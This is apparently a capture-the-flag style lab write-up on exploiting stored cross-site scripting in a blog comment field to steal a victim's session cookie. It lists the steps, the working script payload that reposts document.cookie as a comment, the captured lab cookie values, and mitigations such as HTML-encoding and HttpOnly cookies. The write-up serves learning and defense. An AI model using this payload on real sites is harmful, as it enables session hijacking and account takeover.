# Exploiting XSS to Steal Cookies

## Vulnerability Name

Stored cross-site scripting leading to session hijacking.

## Description

The blog comment field accepted executable HTML/JavaScript. A victim viewing the stored comment executed attacker-controlled script in the lab origin, allowing access to `document.cookie`.

## Exploitation Steps

1. Opened the blog post in Burp's browser and submitted a test comment.
2. Captured the comment submission in Burp Proxy to confirm the writable fields.
3. Posted a stored XSS payload that copied `document.cookie` into a new comment.
4. Waited for the victim browser to view the post and then read the generated cookie comment.
5. Replayed the captured cookie against `/my-account` and confirmed the lab banner changed to `Solved`.

## Payloads Used

```html
<script>setTimeout(()=>{var f=document.forms[0];f.comment.value=document.cookie;f.name.value='cookie-capture3';f.email.value='c3@x.test';f.website.value='http://x.test';f.submit()},1000)</script>
```

Captured victim cookie:

```text
secret=GcykJfeQCsySIJgNBL4H0M9cIPjrPJYw; session=P9HVtyc5Ii02NQnokxxEw03dWOoNIZs3
```

## Mitigation Techniques

- HTML-encode user-supplied comment content before rendering.
- Apply a strict allowlist sanitizer if limited markup is required.
- Mark session cookies as `HttpOnly` to prevent JavaScript access.
- Use CSP as defense-in-depth, not as the primary XSS control.

## Key Learnings

Stored XSS becomes high impact when it runs in an authenticated victim session. Even without external exfiltration, same-origin actions can expose sensitive data through application features such as comments.
